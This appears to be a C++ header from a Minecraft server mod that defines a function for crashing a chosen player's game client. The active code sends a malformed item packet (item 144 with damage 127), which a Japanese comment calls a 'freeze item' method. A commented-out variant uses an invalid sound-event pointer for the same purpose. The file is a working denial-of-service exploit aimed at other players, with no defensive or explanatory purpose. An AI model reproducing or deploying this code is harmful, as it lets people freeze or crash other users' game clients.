#pragma once

#include <libs/mc/item/Item.hpp>
#include <libs/mc/item/ItemInstance.hpp>
#include <libs/mc/network/listener/ServerGamePacketListenerImpl.hpp>
#include <libs/mc/network/packet/clientbound/ClientboundContainerSetSlotPacket.hpp>
#include <libs/mc/internal/boost/shared_ptr.hpp>

void MCServerPlayerCrashPacket(mc::ServerGamePacketListenerImpl *targetPacketListener)
{
    { // フリーズアイテム式
        auto item = mc::ItemInstance::__ct(nullptr, mc::Item::byId(144), 1);

        item->damage = 127;
        mc_boost::shared_ptr<mc::OB_Packet> packet(mc::OB_ClientboundContainerSetSlotPacket::__ct(nullptr, 0, -1, item));
        targetPacketListener->send(packet);
        //item->__dt();
        //packet->deletePacket();
    }

    //{ // 無効なサウンドイベント式
    //    mc_boost::shared_ptr<mc::OB_Packet> packet(mc::OB_ClientboundSoundPacket::__ct(nullptr, (mc::SoundEvent*)(0x10103000), 0.01f, 0.01f));
    //    targetPacketListener->send(packet);
    //    packet->deletePacket();
    //}
}
